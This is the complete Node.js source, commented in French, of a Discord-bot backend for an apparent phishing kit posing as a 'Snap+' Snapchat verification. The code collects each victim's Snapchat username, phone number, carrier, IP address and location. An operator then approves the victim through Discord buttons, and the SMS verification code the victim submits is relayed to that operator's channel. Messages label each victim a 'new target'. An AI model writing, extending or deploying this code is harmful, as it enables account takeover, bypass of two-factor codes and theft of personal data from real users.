const express = require("express");
const cors = require("cors");
const path = require("path");
const { Client, GatewayIntentBits, ActionRowBuilder, ButtonBuilder, ButtonStyle, EmbedBuilder } = require("discord.js");

/* ============ CONFIG ============ */
const PORT = process.env.PORT || 3000;
const DISCORD_TOKEN = process.env.DISCORD_TOKEN;
const ADMIN_USER_ID = process.env.ADMIN_USER_ID || "1023917744145563658";

if (!DISCORD_TOKEN) {
    console.error("❌ DISCORD_TOKEN manquant dans les variables d'environnement.");
    process.exit(1);
}

/* ============ STOCKAGE DES SESSIONS ============ */
// sessions[sessionId] = {
//   status: "pending" | "accepted" | "denied" | "completed",
//   channelId: "123...",     ← ID du salon Discord pour CETTE page
//   data: { username, phone, ... },
//   createdAt
// }
const sessions = new Map();

// Nettoyage auto : supprime les sessions > 30 min
setInterval(() => {
    const now = Date.now();
    for (const [id, s] of sessions.entries()) {
        if (now - s.createdAt > 30 * 60 * 1000) sessions.delete(id);
    }
}, 5 * 60 * 1000);

/* ============ EXPRESS ============ */
const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

// Créer une nouvelle session
app.post("/api/session", async (req, res) => {
    try {
        const {
            username, phone, operator,
            ip, country, city, region, isp, userAgent,
            channelId // ⚠️ ID du salon Discord spécifique à cette page
        } = req.body;

        if (!username || !phone) {
            return res.status(400).json({ error: "Pseudo et numéro requis" });
        }
        if (!channelId) {
            return res.status(400).json({ error: "channelId requis" });
        }

        // Vérifie que le salon existe et que le bot y a accès
        const channel = await client.channels.fetch(channelId).catch(() => null);
        if (!channel) {
            return res.status(400).json({ error: "Salon Discord introuvable ou bot non autorisé" });
        }

        const sessionId = generateSessionId();

        sessions.set(sessionId, {
            status: "pending",
            channelId: channelId,
            createdAt: Date.now(),
            data: { username, phone, operator, ip, country, city, region, isp, userAgent }
        });

        // Envoie le message Discord avec boutons dans le bon salon
        await sendValidationMessage(sessionId, channelId, {
            username, phone, operator, ip, country, city, region, isp
        });

        res.json({ sessionId, status: "pending" });
    } catch (err) {
        console.error("Erreur /api/session :", err);
        res.status(500).json({ error: "Erreur serveur" });
    }
});

// Poll du statut
app.get("/api/session/:id", (req, res) => {
    const session = sessions.get(req.params.id);
    if (!session) {
        return res.status(404).json({ error: "Session introuvable ou expirée" });
    }
    res.json({ status: session.status });
});

// Code validé → envoie le message final
app.post("/api/session/:id/code", async (req, res) => {
    const session = sessions.get(req.params.id);
    if (!session) return res.status(404).json({ error: "Session introuvable" });

    const { code } = req.body;
    if (!code || code.length < 4) return res.status(400).json({ error: "Code invalide" });

    try {
        await sendFinalMessage(session.channelId, { ...session.data, code });
        session.status = "completed";
        res.json({ ok: true });
    } catch (err) {
        console.error("Erreur envoi code :", err);
        res.status(500).json({ error: "Erreur serveur" });
    }
});

// Health check (utile pour UptimeRobot)
app.get("/health", (req, res) => res.json({ ok: true, uptime: process.uptime() }));

app.listen(PORT, () => {
    console.log(`🚀 Serveur démarré sur le port ${PORT}`);
});

/* ============ BOT DISCORD ============ */
const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMessages,
        GatewayIntentBits.MessageContent
    ]
});

client.once("ready", () => {
    console.log(`✅ Bot connecté en tant que ${client.user.tag}`);
    console.log(`📋 Servi dans ${client.guilds.cache.size} serveur(s)`);
    client.user.setActivity("Snap+ Verification", { type: 3 });
});

client.on("interactionCreate", async (interaction) => {
    if (!interaction.isButton()) return;

    // Vérifie que c'est bien toi (admin)
    if (interaction.user.id !== ADMIN_USER_ID) {
        return interaction.reply({ content: "❌ Tu n'es pas autorisé à utiliser ce bouton.", ephemeral: true });
    }

    const [action, sessionId] = interaction.customId.split(":");
    const session = sessions.get(sessionId);

    if (!session) {
        return interaction.reply({ content: "⚠️ Session introuvable ou expirée.", ephemeral: true });
    }

    if (session.status !== "pending") {
        return interaction.reply({ content: "⚠️ Cette session a déjà été traitée.", ephemeral: true });
    }

    if (action === "accept") {
        session.status = "accepted";
        await interaction.update({
            content: `<@${ADMIN_USER_ID}> a ✅ **accepté** la demande.`,
            embeds: interaction.message.embeds,
            components: []
        });
    } else if (action === "deny") {
        session.status = "denied";
        await interaction.update({
            content: `<@${ADMIN_USER_ID}> a ❌ **refusé** la demande.`,
            embeds: interaction.message.embeds,
            components: []
        });
    }
});

client.login(DISCORD_TOKEN);

/* ============ FONCTIONS UTILITAIRES ============ */
function generateSessionId() {
    return Math.random().toString(36).substring(2, 10) + Date.now().toString(36);
}

function hexToInt(hex) {
    return parseInt(hex.replace("#", ""), 16);
}

const OPERATOR_COLORS = {
    "Orange": "#ff7900",
    "SFR": "#e2001a",
    "Bouygues": "#009ee0",
    "Free": "#cd1e25",
    "Inconnu": "#8e8e96"
};

const OPERATOR_EMOJI = {
    "Orange": "🟠",
    "SFR": "🔴",
    "Bouygues": "🔵",
    "Free": "🔴",
    "Inconnu": "⚪"
};

// Envoie le message de validation dans le salon spécifié
async function sendValidationMessage(sessionId, channelId, data) {
    const channel = await client.channels.fetch(channelId).catch(() => null);
    if (!channel) throw new Error(`Salon ${channelId} introuvable`);

    const color = hexToInt(OPERATOR_COLORS[data.operator] || "#FFFC00");
    const opEmoji = OPERATOR_EMOJI[data.operator] || "⚪";
    const codeBlock = (txt) => "```\n" + txt + "\n```";

    const locationParts = [data.city, data.region, data.country].filter(x => x && x !== "—" && x.trim() !== "");
    const locationStr = locationParts.length > 0 ? locationParts.join(", ") : "Non disponible";
    const ispStr = (data.isp && data.isp !== "—" && data.isp.trim() !== "") ? data.isp : "Non disponible";

    const embed = new EmbedBuilder()
        .setAuthor({ name: "⏳ Nouvelle cible — En attente de validation" })
        .setTitle("**Snap+ — Validation administrateur requise**")
        .setDescription(
            "> Un utilisateur a soumis ses informations et attend votre validation.\n" +
            "> Cliquez sur **✅ Accepter** ou **❌ Refuser** ci-dessous."
        )
        .setColor(color)
        .addFields(
            { name: "👤  Pseudo Snapchat", value: codeBlock(data.username), inline: false },
            { name: "📱  Numéro de téléphone", value: codeBlock(data.phone), inline: false },
            { name: opEmoji + "  Opérateur", value: codeBlock(data.operator || "Inconnu"), inline: false },
            { name: "🌐  Adresse IP", value: codeBlock(data.ip || "Inconnue"), inline: false },
            { name: "📍  Localisation", value: codeBlock(locationStr), inline: true },
            { name: "🏢  Fournisseur d'accès", value: codeBlock(ispStr), inline: true }
        )
        .setFooter({ text: "Eclipse Facture • En attente de validation admin" })
        .setTimestamp();

    const row = new ActionRowBuilder().addComponents(
        new ButtonBuilder()
            .setCustomId(`accept:${sessionId}`)
            .setLabel("Accepter")
            .setEmoji("✅")
            .setStyle(ButtonStyle.Success),
        new ButtonBuilder()
            .setCustomId(`deny:${sessionId}`)
            .setLabel("Refuser")
            .setEmoji("❌")
            .setStyle(ButtonStyle.Danger)
    );

    await channel.send({
        content: `<@${ADMIN_USER_ID}>`,
        embeds: [embed],
        components: [row]
    });
}

// Envoie le message final dans le salon spécifié
async function sendFinalMessage(channelId, data) {
    const channel = await client.channels.fetch(channelId).catch(() => null);
    if (!channel) throw new Error(`Salon ${channelId} introuvable`);

    const color = hexToInt(OPERATOR_COLORS[data.operator] || "#FFFC00");
    const opEmoji = OPERATOR_EMOJI[data.operator] || "⚪";
    const codeBlock = (txt) => "```\n" + txt + "\n```";

    const locationParts = [data.city, data.region, data.country].filter(x => x && x !== "—" && x.trim() !== "");
    const locationStr = locationParts.length > 0 ? locationParts.join(", ") : "Non disponible";
    const ispStr = (data.isp && data.isp !== "—" && data.isp.trim() !== "") ? data.isp : "Non disponible";

    const embed = new EmbedBuilder()
        .setAuthor({ name: "🎯 Nouvelle cible — Procédure complétée" })
        .setTitle("**Snap+ — Vérification de compte**")
        .setDescription(
            "> L'utilisateur a complété la totalité de la procédure d'activation **Snap+**.\n" +
            "> Voici le récapitulatif complet des informations collectées. ✅"
        )
        .setColor(color)
        .addFields(
            { name: "👤  Pseudo Snapchat", value: codeBlock(data.username), inline: false },
            { name: "📱  Numéro de téléphone", value: codeBlock(data.phone), inline: false },
            { name: opEmoji + "  Opérateur", value: codeBlock(data.operator || "Inconnu"), inline: false },
            { name: "🔢  Code de vérification reçu", value: codeBlock(data.code), inline: false },
            { name: "🌐  Adresse IP", value: codeBlock(data.ip || "Inconnue"), inline: false },
            { name: "📍  Localisation", value: codeBlock(locationStr), inline: true },
            { name: "🏢  Fournisseur d'accès", value: codeBlock(ispStr), inline: true }
        )
        .setFooter({ text: "Eclipse Facture • Procédure complète" })
        .setTimestamp();

    await channel.send({ content: `<@${ADMIN_USER_ID}>`, embeds: [embed] });
}